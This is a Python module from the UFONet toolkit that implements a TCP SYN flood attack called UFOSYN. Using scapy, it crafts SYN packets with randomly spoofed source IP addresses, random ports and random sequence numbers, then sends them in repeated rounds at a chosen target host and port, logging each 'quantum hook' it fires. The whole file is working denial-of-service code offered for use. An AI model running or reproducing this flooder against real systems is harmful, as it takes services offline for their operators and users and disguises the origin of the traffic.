#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket, time
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet TCP SYN Flooder (UFOSYN)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x	

def synize(ip, port, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            sport = randInt()
            seq = randInt()
            window = randInt()
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except Exception:
                print("[Error] [AI] [UFOSYN] Imposible to resolve IP from target -> [Aborting!]\n")
                break
            TCP_l = TCP()	
            TCP_l.sport = sport
            TCP_l.dport = port
            TCP_l.flags = "S" # SYN
            TCP_l.seq = seq
            TCP_l.window = window
            try:
                send(IP_p/TCP_l, verbose=0)
                print("[Info] [AI] [UFOSYN] Firing 'quantum hook' ["+str(n)+"] -> [FLOODING!]")
                cfg.pace(default=1.0)
            except Exception:
                print("[Error] [AI] [UFOSYN] Failed to engage with 'quantum hook' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [UFOSYN] Failing to engage... -> Is still target online? -> [Checking!]")

class UFOSYN(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] TCP SYN Flooder (UFOSYN) is ready to fire: [" , rounds, "quantum hooks ]")
        target, port = target_host_port(target)
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [UFOSYN] " + str(_gate))
            return
        synize(ip, port, rounds, cfg) # attack with UFOSYN using threading
